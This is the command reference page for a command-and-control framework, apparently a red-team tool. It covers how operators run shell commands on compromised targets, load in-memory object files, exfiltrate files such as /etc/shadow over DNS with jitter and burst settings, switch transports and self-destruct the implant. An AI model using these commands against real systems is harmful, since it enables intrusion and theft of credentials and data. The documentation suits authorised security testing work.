# Commands

## Shell commands

Any string that does not match a built-in command is executed in the target's default shell (`/bin/bash`, `/bin/sh`, or `cmd.exe` on Windows). Output is returned with the chunked result protocol (RESULT_META -> DATA -> RESULT_COMPLETE).

```
whoami
cat /etc/passwd
dir C:\Users
```

Send commands from the beacon page, the Tasks page, or anywhere with `Ctrl+K`. See [Usage](Usage#sending-commands).

## Built-in commands

### BOF -- run a Beacon Object File in-process

Runs a compiled COFF object inside the beacon (HTTP/dual beacons, Windows/amd64). There is no child process and nothing is written to disk.

Send it from the composer with **Load BOF file** (optionally with arguments), or as a task `bof:{"name":...,"args":...,"data":"<base64 COFF>"}`.

- Only beacons on `http` or `dual` transport run it. A DNS-carried task is chunked into subdomain labels, which cannot move an object file. Archon refuses to queue one for a DNS-only beacon, and the beacon refuses the task if its live transport is DNS.
- Requires a `windows/amd64` beacon; other builds answer with an explicit message.
- Objects up to 512 KiB.

See [docs/bof.md](https://github.com/abb3rrant/Unkn0wnC2/blob/main/docs/bof.md) for the loader's supported relocations and Beacon API subset, and for the limits: a faulting object takes the beacon with it.

### exfil -- exfiltrate a file via DNS

Reads a file from disk and transfers it using the label-encoded exfil protocol. The file appears on the **Exfils** page. The beacon's status changes to `exfiltrating` for the duration and reverts to `active` on completion.

```
exfil /path/to/file [flags]
```

| Flag | Default | Description |
|------|---------|-------------|
| `--encrypted` | off | Encrypt frames with the beacon's AES key |
| `--txt` | default | Use TXT record queries |
| `--a` | -- | Use A record queries |
| `--resolver <addr>` | beacon config | Custom DNS resolver (for example `1.2.3.4:53`) |
| `--burst-pkt <n>` | 10 | Chunks per burst before pausing |
| `--burst-ms <ms>` | 5000 | Pause duration between bursts |
| `--min-jitter <ms>` | 100 | Minimum inter-chunk jitter |
| `--max-jitter <ms>` | 500 | Maximum inter-chunk jitter |
| `--max-payload <n>` | auto | Max raw bytes per DNS frame |

Examples:

```
exfil /etc/shadow --encrypted
exfil "/home/user/secret doc.pdf" --encrypted --burst-pkt 5 --burst-ms 10000
exfil C:\Users\admin\data.xlsx --a --resolver 10.0.0.1:53
```

Protocol flow: INIT -> METADATA -> DATA chunks -> COMPLETE. Each frame gets an ACK from the DNS server before proceeding; failed frames are retried automatically. See [Protocol](Protocol#exfil-protocol).

### selfdestruct -- remove the beacon from the target

Stops the beacon loop, deletes the binary from disk, and exits.

```
selfdestruct
```

Alias: `uninstall`

### update_domains -- update Shadow Mesh domains (system command)

Sent automatically by Archon when an operator toggles domains on the beacon page. Not usually issued by hand. Updates the beacon's domain list without a restart.

```
update_domains:["ns1.new-domain.com","ns2.other-domain.net"]
```

### update_transport -- change beacon transport (system command)

Sent by Archon to move a live beacon between DNS, HTTP and dual mode without restarting it. The payload includes the beacon-side listener profile, fallback threshold and HTTP retry interval.

```
update_transport:{"mode":"dual","fallback_after_failures":3,"retry_backoff_secs":60,"listeners":[...]}
```

HTTP-only mode is strict and does not silently fall back to DNS. Dual mode falls back after the configured number of HTTP failures and probes HTTP again after the retry interval.

### setvar -- set a client-side variable

Stores a named variable in the beacon's memory. Variables persist for the lifetime of the process and are expanded in all later commands using `$KEY` or `${KEY}` syntax, just like bash. References inside the value are expanded too, so you can compose variables from existing ones.

```
setvar KEY=VALUE
```

Examples:

```
setvar LHOST=10.0.0.1
setvar LPORT=443
setvar CALLBACK=$LHOST:$LPORT
echo $CALLBACK
exfil /tmp/loot --resolver $LHOST:53
```

Shell environment variables (such as `$HOME` or `$PATH`) that do not match a stored variable pass through to the shell unchanged.

### listvars -- list all stored variables

Returns all variables stored on the beacon, sorted alphabetically.

```
listvars
```

Output format:

```
$CALLBACK=10.0.0.1:443
$LHOST=10.0.0.1
$LPORT=443
```

### unsetvar -- remove a stored variable

Removes a variable from the beacon's memory. Later commands that reference `$KEY` pass through to the shell instead.

```
unsetvar KEY
```
